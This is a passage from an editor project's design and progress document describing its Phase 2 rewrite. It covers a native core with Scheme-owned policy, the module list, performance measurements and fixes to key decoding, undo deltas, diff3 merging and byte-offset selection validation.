# Phase 2: the thin core

Phase 2 is the from-scratch editor. It keeps the architecture proved by the
Kakoune fork while removing Kakoune as the host: a small native substrate owns
only the state and mechanisms that must be safe and fast; editor policy lives
in the extension language. The Phase 2 architecture is complete; subsequent
work extends and hardens this implementation without widening the core by
default.

The Phase 1 tree remains the executable specification. Phase 2 does not need
feature parity before it can grow, but every migrated behavior needs a test
that states which Phase 1 invariant it preserves.

## Boundary

Native code owns:

- persistent buffer storage, byte coordinates, versions, and atomic edits;
- file-backed named buffers with dirty tracking and atomic saves;
- the event loop, process and socket I/O, terminal transport, and rendering;
- capability-enforced handles to those resources.

Scheme owns:

- commands, keymaps, modes, hooks, options, registers, and editor policy;
- selections and editing operators built from atomic buffer transactions;
- workspaces, language clients, pickers, and agent-facing workflows.

The boundary is intentionally narrower than Phase 1's FFI. A feature belongs
in native code only when correctness, latency, or resource authority requires
it there.

## Milestones

1. **Bootstrap (done):** a native host loads the Scheme image; versioned
   buffer primitives support the first Scheme-defined editing command.
2. **Editing kernel (done, first form):** selections, atomic transactions,
   undo/redo, authorship, exact-version rejection, and conflict-detecting stale
   rebase run over persistent rope snapshots; named forks and inert proposal
   branches use O(1) copy-on-write roots, and history exposes replacement bytes
   for incremental consumers.
3. **Server (done, first form):** one event loop, session socket, multiple
   identity-bound and capability-confined clients, contained error frames, and
   a generated agent API projection over named shared buffers and per-client
   views, with roster activity derived from authored transactions.
4. **Viewer (done, first form):** terminal input, Scheme-rendered state,
   selection painting, pushed external-edit updates, and row-level terminal
   damage are present.
5. **Async core (done, first form):** subprocess output joins the native event
   loop, with ordered Scheme delivery, line continuations, append-only output
   buffers, and completion status while clients stay responsive.
6. **Recovery (done, first form):** opt-in per-buffer write-ahead journals
   replay exact bytes, versions, authorship, edits, undo, and redo after a
   process crash and reconstruct persistent undo/redo stacks; event-loop disk
   watching reloads clean files and protects dirty buffers; an opt-in Scheme
   diff3 policy merges external changes into dirty buffers and marks
   overlapping edits in place.
7. **Migration (done, first production-shaped form):** move Phase 1's stock Scheme extensions across,
   extending the native boundary only when a measured constraint demands it.
   The workspace model (identity, ordered roots, opaque metadata,
   boundary-correct `root-of`) and its resolution provider chain (a
   priority-ordered `explicit -> git -> bare` fallback) are migrated as pure
   Scheme policy needing no new native primitive; their tests name the Phase 1
   invariants they preserve. The agent roster is likewise migrated: presence
   is self-reported per identity (allowed even to readonly agents, so
   observers are visible) while edit activity stays derived from authored
   transactions. The menu picker is migrated too: label-to-action bindings are
   Scheme, picker state and mode are per identity, and the viewer paints labels
   and the highlighted index from the render model alone; it reuses the existing
   mode/keymap dispatch and needs no new native primitive. The stock git
   extension migrates too, and is the first migration to justify a new native
   primitive under the boundary rule: a synchronous `core-capture` shell
   mechanism. Git state is captured through it and parsed in Scheme, and the
   status buffer's cursor line maps back to a file so `s`/`u`/`g` stage,
   unstage, and refresh. `git-blame-line` migrates the one-line porcelain blame
   action too, with POSIX quoting that handles apostrophes in paths — the phase-1
   capture-parse-cursor-action loop over a VCS-agnostic core. Roster steering
   closes last: a second migration-driven
   primitive, `core-steer-client`, lets an editor move another client's view to
   a rostered location. An agent publishes its buffer and cursor as presence,
   and steering retargets the follower's native buffer slot, seeds the
   announced cursor, and pushes it a view event — the phase-1 jump/follow model
   with no new coordinate system. The LSP large-subsystem migration is now
   across. Tree-sitter runtime/grammar linking, query services, incremental
   reuse, structural selections, highlighting, and filetype routing are across.
   The pure-Scheme and small-primitive extensions are now across.
   The workspace switcher policy is also across: injected discovery and host
   window providers compose through the ordinary client-local picker, and the
   native cross-session registry supplies secure default discovery.
   The LSP migration is complete through formatting policy: protocol-neutral
   bidirectional subprocess transport supports Scheme-owned framing, JSON,
   coordinates, lifecycle, incremental sync, diagnostics, navigation, hover, and
   references and workspace-symbol picker presentation, completion, rename,
   code actions, inlay hints, document symbols, and document/range formatting.
   [`lsp-plan.md`](lsp-plan.md) records the completed 28-step implementation.

## Scheme editor image

The rewrite has begun above the transaction boundary. `kmacs.scm` is a small,
relocatable bootstrap for modules in `scm/`:

- `runtime.scm` contains pure data helpers;
- `json.scm` is a Scheme JSON reader/writer (object=alist, array=vector,
  null=`'null`) for protocol payloads, keeping the wire format out of the core;
- `lsp-frame.scm` frames a process's stdout by `Content-Length`, the
  length-prefixed analogue of `spawn-line-job`, for the LSP transport;
- `lsp-position.scm` translates LSP `(line, character)` positions and flat byte
  offsets under utf-8 or utf-16, as pure functions over any text;
- `editor.scm` owns the live command registry, late-bound dispatch, hooks,
  validated options, typed register lanes, modes, and keymaps;
- `editing.scm` owns selections, multicursor transforms, yank/delete/paste,
  insertion, and the Scheme-facing undo/redo policy;
- `shared-registers.scm` owns JSON multi-value policy and push/pull commands
  over the narrow atomic cross-session register store;
- `activity.scm` derives per-author and live-client activity from buffer history;
- `movement.scm` owns character, vertical, line, and word movement over decoded
  Unicode records, including goal-column tracking, whole-line selection, and
  oriented extension selections;
- `prompt.scm` owns text entry: a per-identity input line whose submit action
  is a Scheme closure, the counterpart of the picker for free-form input;
- `indent.scm` owns indent and dedent over the lines the selections touch,
  each as a single multicursor transaction;
- `comment.scm` owns line commenting from a per-filetype token registry;
- `regex.scm` is a backtracking regular-expression engine over byte offsets,
  with classes, anchors, alternation, capturing groups, and quantifiers;
- `selection-ops.scm` refines the selection list itself: splitting one
  selection into many and filtering which survive;
- `pipe.scm` filters selections through external commands, trusted-only;
- `search.scm` owns literal text search as a selection producer: all matches,
  matches within the current selections, and stepping with per-identity recall;
- `config.scm` resolves and loads the user init file, error-contained, after
  every stock module, so customization never requires editing the image;
- `help.scm` derives key-binding documentation from the live registries;
- `merge.scm` owns saved/current/disk diff3 policy and conflict presentation;
- `workspace.scm` owns identity, ordered roots, opaque metadata,
  boundary-correct longest-prefix root resolution, and a priority-ordered
  resolution provider chain (explicit, git, bare);
- `roster.scm` owns self-reported per-identity presence joined with
  derived-from-transactions edit activity into one who-is-working view, plus
  steering a client to a rostered location over `core-steer-client`;
- `fuzzy.scm` owns fuzzy matching and dispatch to an external finder;
- `find-file.scm` finds workspace files and buffers through that machinery;
- `grep.scm` searches the project through an external searcher into a picker;
- `jumps.scm` records long-distance moves so they can be walked back;
- `macros.scm` records and replays the key stream into ordinary registers;
- `text-ops.scm` owns case conversion, surrounding, and whitespace trimming;
- `windows.scm` owns window splits — stacked and side by side, as a layout tree
  — as policy over the single buffer pointer;
- `permissions.scm` brokers guarded operations a confined client asks for,
  with approve / deny / always / never and an auto mode;
- `mouse.scm` turns a pointer offset resolved by the viewer into an ordinary
  rebindable action;
- `brackets.scm` matches delimiters by depth over bytes, skipping strings and
  comments when a grammar can say where they are;
- `picker.scm` owns per-identity menu pickers: label-to-action bindings,
  navigation, fuzzy narrowing, and selection over the mode/keymap dispatch;
- `workspace-switcher.scm` composes injected session-discovery and host-window
  providers into workspace, agent, and advertised-buffer picker actions
  without teaching the editor about the host;
- `workspace-dashboard.scm` projects advertised agents, modifications,
  proposals, build/test state, and attention into an attention-first picker;
- `tmux-workspace.scm` adapts those actions to stable tmux targets while
  delegating window creation and agent following to trusted host policy;
- `completion.scm` owns per-identity completion menus: stable prefix/substring
  ranking, navigation, version-stamped replacement ranges, and stale-result
  rejection;
- `git.scm` owns the stock Magit-style git status buffer: capture parsing,
  cursor-to-file mapping, and stage/unstage/refresh over `core-capture`;
- `git-worktrees.scm` discovers porcelain worktree records, joins them to
  advertised workspace sessions, and delegates missing surfaces to host policy;
- `lsp.scm` owns the language-server protocol state machine: handshake,
  request/response correlation, buffer sync, and the diagnostics store;
- `syntax.scm` owns structural-syntax policy over narrow native tree-sitter
  grammar and parse services;
- `stock.scm` defines the initial normal/insert mode commands and mappings;
- `jobs.scm` owns asynchronous job state and output hooks;
- `journal.scm` owns trusted journal lifecycle and recovery commands;
- `folds.scm` stores the byte ranges the viewer paints as a marker; what is
  worth folding is the owner's policy, not the image's.
- `decorations.scm` lets things that are not syntax colour text — search
  matches, TODO keywords, spelling — as window-bounded providers, and marks
  lines in the gutter;
- `proposals.scm` owns proposal branch lifecycle and acceptance policy;
- `marks.scm` owns global named and unnamed selection marks, transaction-based
  anchor mapping, and typed register/mark picker policy;
- `investigation.scm` owns an extension-layer entity graph, hierarchical
  investigation projection, source-location navigation, and scoped durable
  sidecar notes over the owner-only atomic byte store;
- `ibuffer.scm` owns the interactive buffer-list extension and composes its
  visit, annotate, and investigate actions with that graph;
- `capabilities.scm` builds injected worlds for server-bound profiles;
- `signatures.scm` is the single registry for contracts, docs, and tool schemas.

The behavioral test drives the whole intended route—key input to a Scheme
mode/keymap, through a re-definable Scheme command and editing operator, into
one native transaction. Redefining a mapped command changes the next keypress
without remapping it. Hook failures are contained so later hooks still run.
Movement and operators are independent: `w` selects the next word and `d`
deletes whatever is selected, so `w d` composes without an operator-specific
native command. Character motion preserves UTF-8 byte boundaries and selection
orientation; decoding is a narrow native storage service, while Scheme decides
line, word, movement, and extension policy.
Mode state follows the same client-context rule as selections and pickers. A
new connection starts in `normal`; `set-mode`, `handle-key`, and `render-view`
resolve the requesting identity, while batch evaluation retains an independent
fallback context. The multi-client regression enters insert mode through one
client's keymap, proves a peer remains normal, then dispatches Escape only for
the first client.
Picker and completion state are transient: disconnect hooks discard them so a
later connection reusing an identity cannot inherit an abandoned menu. Escape
from insert mode also closes only that client's completion before returning it
to normal mode; a two-client regression proves the peer remains normal with no
menu throughout.

The terminal viewer is interactive; the batch host remains as a deterministic
image harness. Character, line, and next-word motion plus operator composition
are present, and the session event loop keeps the image live across
identity-bound clients. Persistent ropes now structurally share snapshots,
and the viewer emits row damage instead of clearing the terminal after its
first frame. `render-view-window` slices a cursor-centered byte budget directly
from the rope, preserves UTF-8 boundaries, rebases selections/overlays into the
local model, and bounds syntax queries to that window. The terminal requests a
64 KiB window; explicit API consumers may still request the full `render-view`.
Migration now grows Scheme policy on top of these mechanisms.

### Vertical movement and the goal column

Until now the editor had no way to move the cursor up or down a line at all.
`move-lines` adds it, and the invariant that makes `j`/`k` feel right is the
**goal column**: moving down through a short line clamps the cursor, but moving
on must return to the column you started in, so the column is remembered per
identity rather than recomputed from the clamped cursor. Any non-vertical
motion clears it. With several cursors one remembered column cannot describe
them all, so each keeps its own. Columns are counted in characters, not bytes,
so a multibyte line behaves like the grid the user sees.

`select-line` selects the whole line under each cursor including its newline
(and handles a final line without one), so `x` then `d` deletes a line through
the ordinary operators rather than a line-specific command.
`select-previous-word` is the counterpart of `select-next-word`: from mid-word
it selects back to the word start, and from a word start it selects the
previous word. Normal mode binds `j`/`k` to move, `J`/`K` to extend, `x` to
select a line, and `b` to the previous word.

### Movement on slices, not on the whole buffer

Movement used to ask the core to decode **every character in the buffer** —
three times per keystroke, since `move-byte-offset`, `byte-offset->character-index`
and `character-index->byte-offset` each rebuilt the list — and then walk it with
`list-ref`. Measured cost of a single cursor move:

| buffer | before | after |
|---|---|---|
| 20 KB | 26 ms | 3.2 µs |
| 108 KB | 340 ms | 1.9 µs |
| 458 KB | 1,285 ms | 1.9 µs |

The point is not the ratio but the shape: it is now **flat**. One arrow key on
a 458 KB file took 1.3 seconds, on the single-threaded session loop that every
client and agent shares, so one user holding a key froze everyone.

**No native code was added**, which is the part worth keeping. UTF-8 is
self-synchronizing — a continuation byte is `10xxxxxx` and can never be
mistaken for the start of a character — so the boundary either side of any
offset is at most three bytes away, and `core-buffer-slice` was already enough
to find it. Character motion became O(1); line motion costs the length of the
line; scans that may travel far read a chunk at a time, so they cost the
distance travelled rather than the size of the buffer. Byte offsets are the
currency throughout, since selections are byte ranges and converting to
character indices and back was pure overhead on top of being slow. The only
place characters are genuinely the unit is the goal column, which has to count
what the user sees.

Word membership is now decided **per byte**, which is exact rather than an
approximation: every byte of a multibyte character is `>= 128`, and every byte
`>= 128` already counted as part of a word. So word motion needs no decoding at
all.

Two things found on the way, both worth knowing about:

`normalize-range` — which validates **every selection change, on every edit**,
not just movement — computed the buffer's length as
`(core-byte-length (core-buffer-text))`, copying the entire buffer into a
Scheme string to read its length. Twelve sites did this; all now call
`core-buffer-length`, which is O(1). This was the *dominant* remaining cost
after the movement rewrite: it alone accounted for the difference between
500 µs and 2 µs per move on a 108 KB file.

And a crash. Passing the byte test to the scanners as a **procedure** trips a
bug in the s7 optimizer: the call site is specialised for the first procedure
it sees, and a later call with a different one jumps through a null pointer,
taking down the session and every client on it. The scanners therefore name
what they are looking for with a symbol, keeping every call site monomorphic.
It is a quiet trap, because scanning for one thing is always fine — the crash
needs two different scans in a single expression, which is what the regression
test does.

### What a keystroke costs

`bench.sh` measures the thing that decides whether the editor feels alive:
dispatch a key, then render a frame — what a viewer does on every press, on the
single-threaded session loop that every client and agent shares. Each size runs
in a fresh process against a freshly opened buffer, because a long-lived
session accumulates history and caches that quietly flatter or spoil a
measurement. Frames are timed with the cursor **moving**, since holding it
still lets every cache hit.

| buffer | before | after |
|---|---|---|
| 20 KB | 7 ms | 4 ms |
| 108 KB | 15 ms | 4 ms |
| 458 KB | 14 ms | 4 ms |

A scan across every interactive operation found the per-keystroke path was
**entirely** dominated by rendering — movement, editing and selection were all
already in the microseconds. Three things were wrong, and none of them was
where it looked:

**`join` was quadratic.** It appended onto an accumulator in a loop, copying
everything joined so far on every step. Invisible on a handful of items, and
ruinous on the render path, where a syntax-highlighted window produces
thousands of spans: emitting them cost **737 ms**, against 26 ms once the
pieces are collected and concatenated once.

**`json-escape` allocated one string per byte.** Almost no text needs escaping,
so it now copies runs of ordinary bytes in one piece — 24 ms to 7 ms for a
64 KB slice.

**The viewer asked for far more than it could show.** This was the big one, and
it was not in the editor at all. A frame costs what it carries: the editor
escapes the slice and serialises a highlight span for every token in it. The
viewer requested a 32 KiB radius — about a thousand lines of C — to paint a
terminal showing fifty. Cost is linear in that radius:

| radius | spans | frame |
|---|---|---|
| 32 KiB | 5845 | 28 ms |
| 8 KiB | 1489 | 6 ms |
| 4 KiB | 744 | 3 ms |

The viewer now sizes the radius from its own dimensions, which is the only side
that knows them, clamped to a few screens either side of the cursor so that
scrolling and wrapping still have context.

Highlight spans are also cached by **block** rather than by exact range. The
window is centred on the cursor, so it slid on every keystroke and the exact
cache never hit while moving. A first attempt at this rounded every window out
to a 64 KiB block, which broke a property the editor states and tests —
*a render queries only inside its byte window*, which is what stops a large
buffer costing a full-buffer query per frame. Blocks are therefore used only
for windows at least as wide as the block; small windows are queried exactly,
and are cheap enough that there was nothing to buy there anyway.

`search-buffer` is O(n) because it searches the whole buffer, which is what it
is for, and is left alone.

### Undo reports what changed

Undo and redo restore a whole snapshot, but the *change* they represent is
usually one character. Recording it as a whole-buffer replacement was expensive
in three ways at once, and the one that mattered was not the one that looked
worst.

The obvious cost was time: copying and journalling the buffer on every undo.
The real cost was **memory**. `log_change` deep-copies delta text and the
transaction log is kept for the session, so every undo permanently retained a
full copy of the buffer. Sixty inserts and sixty undos on a 458 KB file held
**27 MB** of delta text. That grows without bound.

The third cost was the quietest: a whole-buffer delta tells every incremental
consumer that all of the buffer changed, so tree-sitter could not reuse its
parse tree and re-parsed the file on every undo.

The fix is to skip the bytes the two snapshots already share at each end, which
gives exactly the inverse of the edit being undone. Blocks are compared with
`memcmp` rather than byte at a time, so the scan runs at memory speed while the
copy shrinks to what differs. Both ends are pulled back to character
boundaries: a delta is a byte range, but consumers translate those bytes into
line/character positions, and a boundary inside a character is a coordinate
that does not exist.

| | before | after |
|---|---|---|
| delta text retained (60 undos, 458 KB) | 27,469,110 bytes | 60 bytes |
| undo alone | 4.1 ms | 0.8 ms |
| undo then render — what holding `u` costs | 100 ms | 22 ms |

The last row is the one a user feels, and most of that improvement is the
reparse no longer happening.

**The journal format did not change.** Replay already applied deltas
generically and then checked the result with `snapshots_equal` against the
recovered history, so a smaller equivalent delta replays identically — and a
wrong one fails loudly rather than corrupting silently. The recovery test
confirms it: the reconstructed text, version and modified flag are byte-identical
to before, and only the recorded delta shapes shrank.

### Stock editing commands by composition

The newer stock commands are built from existing pieces rather than as new
operations, so they inherit their behavior instead of reimplementing it.
`change` (`c`) is `delete` composed with entering insert mode, so it yanks,
commits one transaction, and handles multiple cursors exactly as `delete`
already did. `append` (`a`) collapses each selection to its end before
inserting, so it extends what is selected instead of replacing it. `open-below`
(`o`) and `open-above` (`O`) are a line-boundary motion plus an insert — with
the subtlety that opening above must step back over the newline it inserted, or
the cursor lands on the text it just pushed down rather than the new line.

`g` is a prefix mode, following the same pattern as the mark and extension
leaders: `gg` goes to the first line, `ge` to the last, and `gh`/`gl` to the
line bounds. Every goto target leaves the prefix mode as it resolves, so the
prefix cannot be left hanging. `U` binds redo, which had a command but no key.

### Keys that are not characters

A keymap can only bind what it can spell, and for a long time the only special
key this editor could spell was `escape` — hardcoded in the viewer, not in the
editor at all. Everything else arrived as raw bytes and fell through to the
insert-mode default, which typed them. The consequences were not subtle:

- **Enter** arrived as byte 13 and wrote a **carriage return** into the file,
  not a line break;
- **Backspace** arrived as byte 127 and wrote a raw `\x7f` into the file;
- **arrow keys** arrived as the three bytes `\x1b`, `[`, `A`, which left insert
  mode and then ran whatever `[` and `A` happened to be bound to.

So the editor could not be used to type a paragraph, and the failure mode was
silent corruption of the most ordinary operation there is. No test caught it
because the keyboard-only session test typed only *within* one line.

Keys now have **names** — `ret`, `tab`, `backspace`, `delete`, `up`, `down`,
`left`, `right`, `home`, `end`, `pageup`, `pagedown`, `escape` — and there are
three parts to making that work.

`handle-key` **normalises** control bytes to those names before dispatch, so a
caller sending byte 13 and a viewer sending `ret` reach the same binding. That
is what let the change land without breaking every existing key sender. CR and
LF both fold to `ret`, and DEL and BS both to `backspace`, because terminals
disagree about which they send. Other control bytes are left alone — `ctrl-w`
and `ctrl-l` are distinct keys, not named ones — with the deliberate exception
that ctrl-i *is* tab and ctrl-m *is* return, which is why the jump-list binding
on ctrl-i and the completion binding on tab are the same key and now say so.

The viewer **decodes escape sequences** rather than splitting them into bytes,
in both the CSI (`\x1b[`) and SS3 (`\x1bO`) forms, since terminals use either
depending on application cursor mode. A key press can arrive split across
reads — a sequence is several bytes, a character up to four — so a partial tail
is held rather than decoded into nonsense, and `escape` alone is only reported
once an idle timeout confirms nothing followed it.

And insertion **refuses anything that is not one character**. A key that is not
exactly one character is a name, and typing it would write that name into the
file. Testing the *shape* rather than consulting the list of known names is
what makes this hold for names nobody has thought of yet: an escape sequence
the viewer does not recognise is dropped, and if one ever did reach the buffer
it would insert nothing rather than corrupt the file. Input *lines* — the
prompt, the picker filter — use a looser rule that accepts a run of text and
refuses only control bytes and known names, because a prompt is transient,
visible, and cancellable while the buffer is durable and reaches the disk.

The viewer also handles `SIGWINCH` now. A frame is sized from the terminal, so
a resize needs a full repaint rather than a diff against the old geometry.

`viewer-test.sh` drives the decoder directly over the real byte sequences, and
then types a **multi-line file** end to end through the real stack and compares
the bytes on disk — asserting in particular that no `\r` and no `\x7f` reach
it. That is the test whose absence let this survive.

### Tab

Tab was bound to "take this completion" and nothing else, so there was no way
to type indentation at all. It now completes only when a menu is actually open,
and otherwise indents to the next **tab stop** rather than inserting a fixed
run — a partly-indented line lines up instead of drifting by a whole width.
`indent-with-tabs` switches both this and the `>` operator to a tab character.

### Matching brackets

`m` selects from the bracket at or after the cursor to its partner, `M` extends
to it, and `%` just moves, for the vi reflex. Looking down the line rather than
demanding the cursor sit exactly on a delimiter is what makes the motion usable
without aiming first.

Depth counting runs over **bytes**, which is language-agnostic and safe: bracket
characters are ASCII, and every byte of a multibyte character is `>= 128`, so a
byte scan cannot mistake part of one for a delimiter. `matching-pairs` is an
option, so `<>` or others can be added.

The classic failure of a byte scan is matching a brace inside a string or a
comment. This editor already knows where those are — tree-sitter highlight spans
carry `string` and `comment` faces — so brackets inside them are skipped when a
grammar is active, and the scan degrades to plain counting when one is not.
Both behaviours are tested, because the fallback is what a plain scanner would
do rather than a wrong answer. A cursor that *starts* inside a string matches
within it: refusing to match there would be worse than matching naively.

Two performance findings, both the same lesson this project keeps relearning.

The first draft examined every byte from Scheme and took **595 ms** to match
across a 200 KB file — the scan, not the syntax lookup, was the entire expense.
Finding brackets with `string-position` moves the byte walking into C and
visits only the delimiters, which for ordinary code is a few thousand steps
instead of two hundred thousand.

The second: syntax awareness costs a highlight query per block, and an empty
span list was being read as "outside a string", so buffers with *no grammar*
paid for a query per block to learn nothing. Awareness is now switched off when
there is no language, and bounded to `*bracket-syntax-limit*` bytes of scanning
so a pair spanning a whole large file cannot cost unboundedly on the loop every
client shares.

| case | cost |
|---|---|
| a nearby pair — the common one | 0 ms |
| no grammar, scanning 200 KB | 1 ms |
| a pair spanning a 200 KB file | ~18 ms |
| a pair spanning a 1 MB file | ~19 ms — flat, because the bound holds |

Those are measured with the parse warm, which it is after the first frame; a
cold parse of a megabyte costs ~200 ms once, and any render pays it too.

### Not losing the user's work

`quit` was `(core-stop)` and nothing else, so `:quit` with unsaved edits
discarded them without a word. Journals are opt-in per buffer, so by default
those edits were simply gone — silent data loss from the one command whose
entire job is ending the session.

`quit` now refuses while any **file-backed** buffer is modified, naming what is
unsaved; `quit!` discards deliberately, `write-all` saves everything modified,
and `write-quit` does both. A scratch buffer has nowhere to be written and so
never blocks quitting — otherwise the editor would become unquittable the
moment someone typed in `*scratch*`.

Surveying buffers means making each one current in turn, so the caller's buffer
is restored afterwards, and restored **even if a switch raises**: leaving a
client pointed at someone else's buffer would be a worse bug than the one being
fixed.

### Indentation follows the line

A new line starts where the last one did. Without that, writing anything nested
means retyping the leading whitespace on every line, which is the single most
repetitive thing an editor can ask of someone. `o` and `O` carry it too, since
opening a line inside a block is the same problem.

What is copied is the current line's leading whitespace and nothing cleverer.
Deciding that a line ending in `{` should indent *further* is a per-language
judgement and this layer does not know the language; a mode that does can
rebind `insert-newline`. `auto-indent` turns it off.

Splitting a line part-way through its indentation is the ambiguous case, and
the rule is to copy the whitespace *before the cursor*: the text that moves
down then keeps the column it was already at.

### The mouse

A click arrives as a screen **cell**, and turning a cell into a buffer offset
needs the layout: which window was clicked, how wide its gutter is, where its
viewport had scrolled to, and how long lines wrapped. All of that lives in the
viewer, which is the only side that knows how large it is. So the viewer
resolves the cell and reports a byte **offset**, and `mouse.scm` decides what
happens to it — the same division as recentring: geometry to the viewer, policy
to the editor. What a click *does* is an ordinary binding, so `map-mouse` can
rebind it from an init file rather than it being wired into the terminal
client.

Press places the cursor, drag extends from the anchor, and the wheel moves by
`mouse-wheel-lines`. The wheel moves the **cursor**, not the view, because a
viewport here follows the cursor and cannot be scrolled away from it: the frame
is a slice centred on the cursor, so a view detached from it is not a
representable state. Offsets from the viewer are clamped rather than trusted,
since a stale frame can name a byte the buffer no longer has. In a split, a
click activates the window it landed in; a drag deliberately does not, or
sweeping past a window edge would jump.

Reporting is SGR (`\x1b[<b;col;rowM`) because the older fixed-width encoding
cannot express a column past 223, which any ordinary terminal exceeds. It is
switched off on exit, or the shell inherits a terminal that emits escape
sequences whenever the pointer moves.

The property worth testing is that resolution **inverts the layout exactly**:
for every offset the caret can occupy, in every combination of wrapping and
line numbers, clicking where the caret is drawn resolves back to that offset.
The suite checks that exhaustively, plus a scrolled viewport, a line wrapping
past the window height, and a split where headers and the status line resolve
to nothing rather than to a stray offset.

Building this surfaced an unrelated bug. A terminal whose window size was never
set reports **0x0 without raising** — a fresh pty does exactly this — so the
fallback never triggered, the body clipped to a single row, and every cell
below it resolved to nothing. A degenerate answer is now treated as no answer.

### The prompt, and mode defaults

`handle-key` dispatches nullary commands, so a key could run an action but
never *supply an argument*: there was no way to type a search pattern, a file
name, or a rename target. The prompt is that missing primitive — the
counterpart of the picker, which chooses among known options, for free-form
text. It has deliberately the same shape: state per identity, mode per
identity, the viewer painting from the render model, and the action held here
as a Scheme closure. `open-prompt` takes a label and a callback that receives
the entered text; `open-prompt-for` names the client for asynchronous
producers, as `open-picker-for` does. Submit closes the prompt *before* running
the action, so the action may open another prompt or picker without the close
clobbering it, and a failing action is contained to a message rather than
unwinding into the key dispatcher.

Text entry reuses the existing key path rather than adding a dispatch rule.
Insert mode's "any unbound key is typed text" behavior was hardcoded into
`handle-key`; it is now a registered **mode default**, so the prompt claims the
same mechanism with `set-mode-default`. The consequence worth testing is that
inside a prompt the characters `j`, `n`, and `d` type literally instead of
moving and deleting — the suite asserts the buffer is untouched.

`/` binds the search prompt, which is what makes the search feature reachable:
before it, a user could press `n` to repeat a pattern that nothing could set.

### Indentation

Indent works from the selections like every other operator, so the lines it
touches are the lines the selections touch and `x` (select line) or a vertical
extension composes with `>` without indent knowing about either. Each command
is a single multicursor transaction, so a block indent is undone by one `u` and
appears as one entry in the change stream, and dedenting an already-flush line
commits nothing rather than an empty transaction. Dedent removes one leading
tab or up to `indent-width` spaces. Afterwards the affected block stays
selected, so repeating `>` indents the same lines again instead of drifting.

### Line commenting

The comment token is a per-filetype registration rather than something derived
from the syntax tree: a parser can tell you where a comment *is*, but not which
token to write to create one, and a buffer being edited is frequently not
parseable at that moment anyway. Like indent it works from the selections and
commits one transaction, and it inserts at each line's first non-blank
character so comments align with the existing indentation instead of jumping to
column zero. Blank lines are skipped.

Toggling is decided for the block as a whole: only if every affected non-blank
line is already commented does the block uncomment. Deciding per line would
leave a mixed block flip-flopping and never converging — a partly commented
block instead becomes fully commented, and the next toggle clears it.

### Regular expressions

Search began literal, with the entry points written so a real matcher could
replace the literal one underneath. `regex.scm` is that matcher: a backtracking
engine supporting classes, `\d`/`\w`/`\s` and their negations, anchors,
alternation, capturing groups, and `*` `+` `?` with lazy forms plus `{n,m}`
counted repetition. It stays in Scheme by the boundary rule — pure data
transformation, no resource authority, not on the per-keystroke path. It
matches **bytes**, so offsets stay consistent with every other coordinate in
the image and a multibyte character is matched by its byte sequence. A
zero-width match still advances the scan, so an empty-matching pattern
terminates rather than spinning.

Backtracking has an exponential worst case — `(a+)+b` against a long run of
`a` is the classic example — and matching runs on the request path, so an
unbounded search would freeze the event loop for *every* client of a session,
and an editor-profile agent could trigger that through the signed surface. A
step budget bounds it: the attempt raises `regex-too-complex` instead of
hanging, and because the error propagates out of the scan one pathological
position ends the call rather than repeating at every position. Ordinary
patterns use orders of magnitude fewer steps, and a 20,000-character match
still succeeds well inside the budget.

Regex is an explicit surface rather than a replacement for literal search: `/`
stays literal because that is predictable and needs no escaping, while
`select-regex-matches` selects every match and `s` narrows the current
selections by a pattern, as in Kakoune. Because both produce selections,
everything downstream is unchanged.

`regex-replace-all` expands `\1`-style capture references, and does so **per
match** — each match computes its own replacement text, which the multicursor
replace already supported by accepting one string per selection. So
`(\w+)@(\w+)` with `\2:\1` rewrites `bob@host` to `host:bob` across a whole
buffer in one transaction.

### A conflict that covered only half of itself

`merge-disk-buffer` runs when a file changed on disk under a buffer with
unsaved edits — the moment where a wrong answer costs somebody real work and
does it quietly.

A conflict used to take exactly **one hunk from each side** and then jump the
cursor to the far end of the pair. Anything else starting inside that span
stayed in its list. Two things followed, and the loud one was the smaller one:

- its text was **never emitted** — a change silently dropped from the middle of
  a conflict;
- the next turn of the loop was handed a hunk beginning *before* the position it
  had already reached, fell through to a branch that assumed the other side
  still had hunks, and took `cdr` of the empty list. `merge-disk-buffer` raised
  instead of merging.

A conflicting region now grows until neither side has another hunk starting
inside it — draining the two alternately, because taking from one can push the
edge out far enough to pull in another from the other. And each side's block is
**that side's version of the region**, reconstructed by applying its hunks to
the base lines the region covers, rather than a concatenation of its hunks. The
difference is the lines a side *kept* inside a widened span: leaving them out
presents its version as something it never was, and offers the user a choice
neither of them wrote.

GNU `diff3` produces exactly the two blocks this now produces for the case that
raised, which is what makes the fix right rather than merely different.

**On diff3 as an oracle**, since the temptation is to compare everything against
it: merge is not a function with one right answer at the boundaries. Two correct
implementations legitimately differ on where a conflict begins, and `diff3 -m`
conflicts on adjacent *independent* changes that this one merges cleanly — and
reports a conflict when both sides made the *same* change. So the differential
is confined to the case where both call the merge clean; there the answer is not
a judgement call and the texts must be identical. The rest is checked as
invariants: only one side changed means the answer is that side exactly,
swapping the sides preserves the conflict count, a counted conflict is a marked
one, and no line appears in the output that was not in one of the three inputs.

### Selections that survived the text moving under them

The whole image is byte-indexed, which is the right call: one coordinate system
for selections, folds, highlights, the journal and the wire. The price is that
an offset is *just a number*, so an offset that has stopped making sense looks
exactly like one that still does.

Nothing recomputed a selection when the buffer changed without going through
the selection operators — and three ordinary paths do exactly that: **undo,
redo and reload**. The offsets simply stayed where they were.

```scheme
(set-selections '((0 2))) (replace-selections "a")   ; "éb" -> "ab", cursor at 1
(undo)                                               ; back to "éb", cursor STILL 1
(insert-text "X")                                    ; and 1 is inside the é
```

That last line wrote a stray UTF-8 continuation byte into the buffer: mojibake,
saved to disk on the next write, with nothing said. The other half of the same
defect is kinder and more confusing — an offset left past the end of a shorter
buffer, where the transaction is refused and the refusal lands on whatever the
user pressed *next*, several keys away from the thing that invalidated it.

Validated on **read** rather than at each of those three sites, because a fourth
one is only a matter of time, and read time is where the funnels are: every
selection-driven edit is built from `selection-ranges`, and everything else asks
`selections`. An offset is clamped into the buffer and snapped back to the start
of the character containing it — a continuation byte is `10xxxxxx` and can never
begin one, so landing on it *is* the test.

The affordability comes from a **stamp**. Checking a boundary costs a one-byte
read, which at ten thousand multicursors is milliseconds, so it happens once per
`(buffer, version)` rather than once per call; the steady state, where nothing
has changed, costs a comparison. Measured on the paths that matter: single
cursor edits and a five-thousand-cursor replace are unchanged, and the render
loop is 0.36 ms → 0.38 ms a frame.

Found by driving random key sequences over deliberately multibyte text —
two-, three- and four-byte characters, plus a combining mark — and asserting
after **every** step that each endpoint is still a character boundary, still in
range, and that the buffer's length and its own codepoint table agree. It took
about fifty sessions to surface, and all three failures were the key after an
undo.

### What a differential test finds that a written one does not

Three of the hardest things here were checked against a second implementation
